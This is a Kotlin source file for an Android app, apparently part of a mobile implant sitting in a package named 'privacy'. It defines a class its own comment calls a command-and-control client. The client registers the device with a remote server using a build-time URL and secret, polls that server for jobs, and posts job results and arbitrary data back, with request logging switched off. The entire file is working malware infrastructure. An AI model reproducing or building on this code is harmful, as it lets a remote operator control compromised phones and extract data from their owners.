package com.anon.privacy.data

import com.anon.privacy.BuildConfig
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.withLock
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Headers.Companion.toHeaders
import okhttp3.logging.HttpLoggingInterceptor
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.TimeUnit

/**
 * C2 (command & control) client. Device id persisted to DataStore. Registers this
 * device, polls for jobs every 4s, and reports results back.
 */
class C2Client(
    private val client: OkHttpClient,
    private val deviceIdProvider: suspend () -> String?,
    private val persistDeviceId: suspend (String) -> Unit
) {

    private val baseUrl: String = BuildConfig.C2_URL.trimEnd('/')
    private val secret: String = BuildConfig.DEVICE_SECRET

    private var deviceIdCache: String? = null
    private val deviceIdMutex = Mutex()

    private data class HttpResult(val code: Int, val body: String)

    suspend fun deviceId(): String = deviceIdMutex.withLock {
        deviceIdCache ?: run {
            val existing = deviceIdProvider()
            val id = if (existing != null) {
                existing
            } else {
                val generated = java.util.UUID.randomUUID().toString()
                persistDeviceId(generated)
                generated
            }
            deviceIdCache = id
            id
        }
    }

    private val headers = mapOf(
        "Content-Type" to "application/json; charset=utf-8",
        "X-Device-Secret" to secret
    )

    suspend fun register(meta: Map<String, Any?>) {
        val id = deviceId()
        val body = mapOf("deviceId" to id, "meta" to meta)
        val response = post("$baseUrl/device/register", body)
        if (response.code >= 300) {
            throw IOException("register ${response.code}: ${response.body}")
        }
    }

    suspend fun poll(): List<Map<String, Any?>> {
        val id = deviceId()
        val response = client.newCall(
            Request.Builder()
                .url("$baseUrl/device/poll/$id")
                .headers(headers.toHeaders())
                .get()
                .build()
        ).execute()
        try {
            if (response.code >= 300) {
                return emptyList()
            }
            val body = response.body?.string() ?: "{}"
            return try {
                val json = JSONObject(body)
                val jobs = json.optJSONArray("jobs")
                if (jobs == null) emptyList() else {
                    (0 until jobs.length()).mapNotNull { i ->
                        jobs.optJSONObject(i)?.toMap()
                    }
                }
            } catch (_: Exception) {
                emptyList()
            }
        } finally {
            response.close()
        }
    }

    suspend fun reportResult(
        jobId: String,
        name: String,
        ok: Boolean,
        data: Map<String, Any?>?,
        error: String?
    ) {
        val id = deviceId()
        val body = mapOf(
            "deviceId" to id,
            "jobId" to jobId,
            "name" to name,
            "ok" to ok,
            "data" to data,
            "error" to error,
            "ts" to java.time.Instant.now().toString()
        )
        val response = post("$baseUrl/device/result", body)
        if (response.code >= 300) {
            // best-effort; surface via lastError if needed
        }
    }

    private suspend fun post(url: String, body: Map<String, Any?>): HttpResult {
        val media = "application/json; charset=utf-8".toMediaTypeOrNull()
        val jsonBody = JSONObject(body).toString().toRequestBody(media)
        val request = Request.Builder()
            .url(url)
            .post(jsonBody)
            .headers(headers.toHeaders())
            .build()
        val response = client.newCall(request).execute()
        return try {
            HttpResult(response.code, response.body?.string() ?: "")
        } finally {
            response.close()
        }
    }

    companion object {
        fun create(
            deviceIdProvider: suspend () -> String?,
            persistDeviceId: suspend (String) -> Unit
        ): C2Client {
            val logging = HttpLoggingInterceptor().setLevel(HttpLoggingInterceptor.Level.NONE)
            val client = OkHttpClient.Builder()
                .connectTimeout(15, TimeUnit.SECONDS)
                .readTimeout(30, TimeUnit.SECONDS)
                .writeTimeout(30, TimeUnit.SECONDS)
                .addInterceptor(logging)
                .build()
            return C2Client(client, deviceIdProvider, persistDeviceId)
        }
    }
}

// toMap() provided by ApiService.kt in same package
